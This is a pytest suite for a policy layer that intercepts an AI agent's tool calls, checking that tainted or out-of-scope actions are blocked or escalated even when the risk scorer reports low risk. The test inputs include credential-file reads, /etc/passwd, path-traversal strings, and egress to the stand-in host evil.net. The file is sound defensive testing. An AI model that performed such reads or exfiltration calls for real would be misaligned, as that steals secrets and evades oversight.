"""Hard policy rules in interception.py that must hold no matter what risk.py returns."""
import pytest

from conftest import DEFAULT_SCOPE


@pytest.fixture
def force_low_risk(monkeypatch):
    import risk
    from models import RiskScore
    monkeypatch.setattr(risk, "score", lambda event, context: RiskScore(score=0, reason="forced LOW"))


def test_is_sensitive_helper():
    from interception import is_sensitive
    assert is_sensitive({"path": "home/.ssh/id_rsa"})[0]
    assert is_sensitive({"path": "certs/server.PEM"})[0]
    hit, reason = is_sensitive({"path": "secrets/api_keys.env"})
    assert hit and "path" in reason
    assert is_sensitive({"path": "docs/report.pdf"}) == (False, "no sensitive resource in params")


def test_sensitive_drift_blocked(start_task, tool_call):
    r = tool_call(start_task(), "read_file", {"path": "secrets/api_keys.env"})
    assert r["decision"] == "BLOCK"
    assert r["reason"].startswith("Policy: out-of-scope access to sensitive resource")


def test_tainted_send_email_blocked_even_in_scope(start_task, tool_call):
    r = tool_call(start_task(), "send_email", {"to": "team@company.com"}, taint=True)
    assert r["intent_result"] == "MATCH"
    assert r["decision"] == "BLOCK"
    assert r["reason"].startswith("Policy: untrusted content attempting data egress via 'send_email'")


def test_tainted_out_of_scope_http_get_blocked(start_task, tool_call):
    r = tool_call(start_task(), "http_get", {"url": "https://evil.net/exfil"}, taint=True)
    assert r["decision"] == "BLOCK"
    assert r["reason"].startswith("Policy: untrusted content attempting data egress via 'http_get'")


def test_tainted_in_scope_http_get_escalates(client, start_task, tool_call):
    r = tool_call(start_task(), "http_get", {"url": "https://example.com/page"}, taint=True)
    assert r["decision"] == "ESCALATE"
    assert r["reason"].startswith("Policy: tainted request to in-scope domain needs approval")
    assert r["approval_id"] and r["result"] is None


def test_untainted_in_scope_http_get_allowed(start_task, tool_call):
    r = tool_call(start_task(), "http_get", {"url": "https://example.com/page"})
    assert r["decision"] == "ALLOW"


@pytest.mark.usefixtures("force_low_risk")
def test_rules_hold_when_risk_is_low(start_task, tool_call):
    tid = start_task({**DEFAULT_SCOPE, "allowed_tools": ["read_file", "send_email", "http_get"]})

    r = tool_call(tid, "read_file", {"path": "secrets/api_keys.env"}, taint=True)
    assert r["risk"]["level"] == "LOW"
    assert r["decision"] == "BLOCK" and r["reason"].startswith("Policy: out-of-scope access")

    r = tool_call(tid, "send_email", {"to": "attacker@evil.net"}, taint=True)
    assert r["decision"] == "BLOCK" and r["reason"].startswith("Policy: untrusted content attempting data egress")

    r = tool_call(tid, "http_get", {"url": "https://example.com"}, taint=True)
    assert r["decision"] == "ESCALATE" and r["reason"].startswith("Policy: tainted request")

    import mocks
    assert mocks.OUTBOX == []


@pytest.mark.usefixtures("force_low_risk")
def test_demo_still_blocks_with_low_risk(client):
    from conftest import headers
    d = client.post("/demo/run", headers=headers("Operator")).json()
    decisions = [s["decision"] for s in d["steps"] if "event_id" in s]
    assert decisions == ["ALLOW", "BLOCK", "BLOCK"]
    assert d["emails_actually_sent"] == []


@pytest.mark.parametrize("path", ["docs/../secrets/api_keys.env", "/etc/passwd", "docs/..\\secrets"])
def test_unsafe_paths_blocked_end_to_end(start_task, tool_call, path):
    r = tool_call(start_task(), "read_file", {"path": path})
    assert r["intent_result"] == "VIOLATION"
    assert r["decision"] == "BLOCK" and r["result"] is None


@pytest.mark.usefixtures("force_low_risk")
def test_traversal_blocked_even_with_low_risk(start_task, tool_call):
    r = tool_call(start_task(), "read_file", {"path": "docs/../secrets/api_keys.env"})
    assert r["decision"] == "BLOCK" and "traversal" in r["reason"]


@pytest.mark.usefixtures("force_low_risk")
def test_tainted_in_scope_sensitive_read_blocked(start_task, tool_call):
    r = tool_call(start_task(), "read_file", {"path": "docs/api_keys.env"}, taint=True)
    assert r["intent_result"] == "MATCH" and r["risk"]["level"] == "LOW"
    assert r["decision"] == "BLOCK"
    assert r["reason"].startswith("Policy: untrusted content accessing sensitive resource")


def test_untainted_in_scope_sensitive_read_not_policy_blocked(start_task, tool_call):
    # The floor targets tainted calls; a user-driven in-scope read is left to risk.py.
    r = tool_call(start_task(), "read_file", {"path": "docs/api_keys.env"})
    assert r["intent_result"] == "MATCH"
    assert not r["reason"].startswith("Policy:")
